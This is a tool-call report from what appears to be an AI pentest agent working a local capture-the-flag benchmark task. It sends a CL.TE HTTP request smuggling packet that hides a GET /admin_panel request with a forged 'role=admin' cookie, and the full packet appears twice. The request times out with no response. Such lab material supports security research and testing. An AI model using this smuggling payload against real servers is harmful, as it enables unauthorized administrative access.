# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N2gQw6DpkDhl2SRBOqSkkfNl4p
- **Identifier**: clte_inband_admin_v2

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 2048
max-requests: 100
method: GET
packet: "POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n5e\r\nGET /admin_panel HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nCookie: role=admin\r\n\r\n0\r\n\r\n"
query: {}
redirect-times: 0
runtime_id: d5123641-8796-4f39-bcbc-9a6a5ebdd89c
save-packet: true
timeout: 10
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 0,
  "duration_ms": 10002,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": false,
  "status_code": null,
  "transport_error": "read first byte failed: read tcp 127.0.0.1:55034-\u003e127.0.0.1:33068: i/o timeout"
}

OBSERVATIONS:
[info] request: POST http://127.0.0.1:33068/login
[info] request packet (273 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:33068
User-Agent: Mozilla/5.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
Connection: keep-alive

5e
GET /admin_panel HTTP/1.1
Host: 127.0.0.1:33068
Cookie: role=admin

0


[error] HTTP request failed: read first byte failed: read tcp 127.0.0.1:55034->127.0.0.1:33068: i/o timeout. Recovery: inspect the generated request packet above, verify URL/DNS/TLS/proxy and authentication headers, then retry; increase timeout only for a known-slow endpoint, or use packet mode for exact bytes. No response packet was received.


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/aispace/1_session_20261205_bdd6d/task_plan-task967cdb26-861f-4a66-b098-8a1713a17ec6_走私利用与_flag_获取/tool_calls/9_do_http_request_clte_inband_admin_v2/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/aispace/1_session_20261205_bdd6d/task_plan-task967cdb26-861f-4a66-b098-8a1713a17ec6_走私利用与_flag_获取/tool_calls/9_do_http_request_clte_inband_admin_v2/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/aispace/1_session_20261205_bdd6d/task_plan-task967cdb26-861f-4a66-b098-8a1713a17ec6_走私利用与_flag_获取/tool_calls/9_do_http_request_clte_inband_admin_v2/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/aispace/1_session_20261205_bdd6d/task_plan-task967cdb26-861f-4a66-b098-8a1713a17ec6_走私利用与_flag_获取/tool_calls/9_do_http_request_clte_inband_admin_v2/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/aispace/1_session_20261205_bdd6d/task_plan-task967cdb26-861f-4a66-b098-8a1713a17ec6_走私利用与_flag_获取/tool_calls/9_do_http_request_clte_inband_admin_v2/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/aispace/1_session_20261205_bdd6d/task_plan-task967cdb26-861f-4a66-b098-8a1713a17ec6_走私利用与_flag_获取/tool_calls/9_do_http_request_clte_inband_admin_v2/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/aispace/1_session_20261205_bdd6d/task_plan-task967cdb26-861f-4a66-b098-8a1713a17ec6_走私利用与_flag_获取/tool_calls/9_do_http_request_clte_inband_admin_v2/manifest.json)
